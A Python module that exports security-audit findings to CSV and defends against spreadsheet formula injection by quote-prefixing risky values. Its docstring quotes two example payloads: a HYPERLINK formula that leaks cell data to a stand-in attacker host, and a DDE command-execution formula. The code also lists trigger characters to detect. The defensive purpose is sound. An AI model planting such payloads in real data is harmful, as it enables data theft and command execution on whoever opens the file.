"""CSV report exporter: one row per finding.

Pure function: ScanResult in, bytes out. No disk, no network, no HTTP.

Security: CSV (formula) injection
---------------------------------
Several columns carry data that comes from the audited environment and can be
chosen by whoever controls it: bucket names, security group names and ids,
rule descriptions echoed in finding descriptions, ARNs. Spreadsheet programs
(Excel, LibreOffice Calc, Google Sheets) treat a cell that starts with ``=``,
``+``, ``-`` or ``@`` as a formula, and some also do so after a leading TAB or
CR. A resource named ``=HYPERLINK("https://attacker/?"&A1,"open")`` or a DDE
payload such as ``=cmd|'/c calc'!A1`` would then run on the analyst's machine
when the report is opened: the auditor would become the attack vector.

Neutralization (OWASP "CSV Injection" guidance): any value that a spreadsheet
could read as a formula is prefixed with a single quote (``'``). Spreadsheets
treat a leading quote as "this cell is text", so the content is displayed
instead of evaluated. A value is treated as dangerous when:

- its first character is a trigger: ``= + - @``, TAB, CR or LF; or
- its first non-whitespace character is ``= + - @`` (some importers trim
  leading spaces before deciding, e.g. LibreOffice with "trim spaces"); or
- it starts with a full-width variant (U+FF1D, U+FF0B, U+FF0D, U+FF20), which some localized
  spreadsheet versions normalize to the ASCII operator.

The rule is applied to every column, not only to the ones known to hold
untrusted data today: a check added later must not be able to forget it.
Trade-off: a legitimate value such as ``-1`` is exported as ``'-1``. The CSV
is meant for reading in a spreadsheet; the JSON report keeps the exact,
unaltered data for machine processing.

Other format decisions
----------------------
- ``csv`` module from the standard library, never string concatenation, so
  commas, quotes and line breaks inside values are quoted per RFC 4180.
- Every field is quoted (``QUOTE_ALL``), as OWASP also recommends.
- UTF-8 with a BOM: Excel on Windows assumes the legacy ANSI code page for a
  CSV without a BOM and would garble accented text (``ação`` -> ``aÃ§Ã£o``).
  The BOM is the signal Excel uses to read the file as UTF-8; LibreOffice and
  most parsers (Python ``utf-8-sig``, pandas) handle it transparently.
- Rows keep the order of ``ScanResult.findings`` and columns are fixed in
  ``CSV_COLUMNS``, so two exports of the same result are byte-identical.
"""

from __future__ import annotations

import csv
import io

from app.core.models import Finding, ScanResult

CSV_MEDIA_TYPE = "text/csv; charset=utf-8"

CSV_COLUMNS: tuple[str, ...] = (
    "finding_id",
    "check_id",
    "title",
    "severity",
    "status",
    "service",
    "resource_id",
    "resource_type",
    "resource_arn",
    "region",
    "account_id",
    "description",
    "remediation_summary",
    "remediation_cli",
    "false_positive_note",
    "detected_at",
)

# Characters that make a spreadsheet evaluate a cell when they come first.
_FORMULA_TRIGGERS = frozenset("=+-@\t\r\n")
# Operators that still trigger after leading whitespace is trimmed, plus their
# full-width (U+FF1D, U+FF0B, U+FF0D, U+FF20) forms.
_FORMULA_OPERATORS = frozenset("=+-@\uff1d\uff0b\uff0d\uff20")
_UTF8_BOM = "\ufeff"


def neutralize_formula(value: str) -> str:
    """Return ``value`` made safe to open in a spreadsheet (see module docstring)."""
    if not value:
        return value
    if value[0] in _FORMULA_TRIGGERS or value[0] in _FORMULA_OPERATORS:
        return "'" + value
    stripped = value.lstrip()
    if stripped and stripped[0] in _FORMULA_OPERATORS:
        return "'" + value
    return value


def _row(finding: Finding) -> dict[str, str]:
    values: dict[str, str | None] = {
        "finding_id": finding.finding_id,
        "check_id": finding.check_id,
        "title": finding.title,
        "severity": finding.severity.value,
        "status": finding.status.value,
        "service": finding.service,
        "resource_id": finding.resource_id,
        "resource_type": finding.resource_type,
        "resource_arn": finding.resource_arn,
        "region": finding.region,
        "account_id": finding.account_id,
        "description": finding.description,
        "remediation_summary": finding.remediation.summary,
        "remediation_cli": finding.remediation.cli_command,
        "false_positive_note": finding.false_positive_note,
        # detected_at is UTC (normalized by the model); "Z" is ISO 8601 for UTC.
        "detected_at": finding.detected_at.isoformat().replace("+00:00", "Z"),
    }
    return {key: neutralize_formula(value or "") for key, value in values.items()}


def export_csv(result: ScanResult) -> bytes:
    """Serialize the findings of a scan result as CSV (UTF-8 with BOM)."""
    buffer = io.StringIO(newline="")
    writer = csv.DictWriter(
        buffer,
        fieldnames=CSV_COLUMNS,
        quoting=csv.QUOTE_ALL,
        lineterminator="\r\n",  # RFC 4180
    )
    writer.writeheader()
    for finding in result.findings:
        writer.writerow(_row(finding))
    return (_UTF8_BOM + buffer.getvalue()).encode("utf-8")
